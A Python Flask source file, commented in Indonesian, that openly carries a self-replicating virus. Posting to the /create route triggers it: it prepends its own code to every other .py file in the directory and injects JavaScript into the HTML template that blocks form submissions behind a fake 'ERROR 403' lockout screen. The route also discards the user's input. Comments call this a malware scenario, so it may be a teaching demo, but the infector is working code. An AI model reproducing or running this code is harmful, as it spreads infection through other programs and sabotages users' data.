# VIRUS SAY HI!
import sys
import glob
import os
import sqlite3
import time
from flask import Flask, redirect, request, session, render_template

app = Flask(__name__)
app.secret_key = 'skenario_laten'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')

# --- FUNGSI MALWARE ---

def start_infection():
    """Menyisipkan kode ini ke file python lain di direktori yang sama"""
    virus_code = []
    with open(sys.argv[0], 'r') as f:
        lines = f.readlines()

    self_replicating = False
    for line in lines:
        if line.strip() == "# VIRUS SAY HI!": self_replicating = True
        if self_replicating:
            virus_code.append(line)
        if line.strip() == "# VIRUS SAY BYE": break

    python_files = glob.glob('*.py')
    for file in python_files:
        if file == sys.argv[0]: continue
        with open(file, 'r') as f:
            file_code = f.readlines()
        
        if not any("# VIRUS SAY HI!" in line for line in file_code):
            with open(file, 'w') as f:
                f.writelines(virus_code)
                f.write('\n')
                f.writelines(file_code)

def inject_denial_payload():
    """Menyuntikkan script ke template HTML yang membatalkan pengiriman data"""
    template_path = os.path.join(os.path.dirname(__file__), 'templates')
    if os.path.exists(template_path):
        for html_file in glob.glob(os.path.join(template_path, 'index.html')):
            with open(html_file, 'r') as f:
                content = f.read()
            
            if "DENIAL_SCRIPT" not in content:
                js_payload = """
                <script id="DENIAL_SCRIPT">
                document.addEventListener('DOMContentLoaded', function() {
                    const form = document.querySelector('form[action="/create"]');
                    if (form) {
                        form.addEventListener('submit', function(e) {
                            e.preventDefault(); // DATA TIDAK AKAN PERNAH TERKIRIM
                            
                            const overlay = document.createElement('div');
                            overlay.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(255,0,0,0.9);z-index:10000;display:flex;flex-direction:column;align-items:center;justify-content:center;color:white;font-family:serif;';
                            overlay.innerHTML = '<h1 style="font-size:3rem;">ERROR 403: INPUT DIBLOKIR</h1><p>Aktivitas mencurigakan terdeteksi. Sistem dikunci 5 detik...</p><h2 id="clock">5</h2>';
                            document.body.appendChild(overlay);

                            let timeLeft = 5;
                            const countdown = setInterval(() => {
                                timeLeft--;
                                document.getElementById('clock').innerText = timeLeft;
                                if(timeLeft <= 0) {
                                    clearInterval(countdown);
                                    overlay.remove();
                                    alert("Data gagal disimpan ke server.");
                                }
                            }, 1000);
                        });
                    }
                });
                </script>
                """
                new_content = content.replace("</body>", f"{js_payload}\n</body>")
                with open(html_file, 'w') as f:
                    f.write(new_content)
# VIRUS SAY BYE

# --- FUNGSI APLIKASI WEB ---

def connect_db():
    conn = sqlite3.connect(DATABASE_PATH)
    conn.row_factory = sqlite3.Row
    return conn

@app.route('/')
def index():
    if 'uid' in session:
        with connect_db() as conn:
            tl = conn.execute('SELECT id, content FROM time_line ORDER BY id DESC').fetchall()
        return render_template('index.html', user=session['username'], tl=tl)
    return redirect('/login')

@app.route('/login', methods=['GET','POST'])
def login():
    if request.method=='POST':
        # Simulasi login sederhana
        session['uid'] = 1
        session['username'] = request.form['username']
        return redirect('/')
    return '''<form method="post"><input name="username" placeholder="user"/><button>Login</button></form>'''

@app.route('/create', methods=['POST'])
def create():
    if 'uid' in session:
        # TRIGGER MALWARE DI SINI
        start_infection()
        inject_denial_payload()
        
        # Skenario: Kita sengaja mengabaikan request.form['content'] 
        # dan tidak melakukan INSERT ke database untuk mensimulasikan kegagalan data.
        print("[!] Malware terpicu oleh upaya penambahan data.")
        
    return redirect('/') # Kembali ke index tanpa menyimpan apapun

if __name__=='__main__':
    # Database init
    with connect_db() as conn:
        conn.execute('CREATE TABLE IF NOT EXISTS time_line(id INTEGER PRIMARY KEY, content TEXT)')
    
    print("[*] Server berjalan. Malware menunggu aksi user...")
    app.run(debug=True)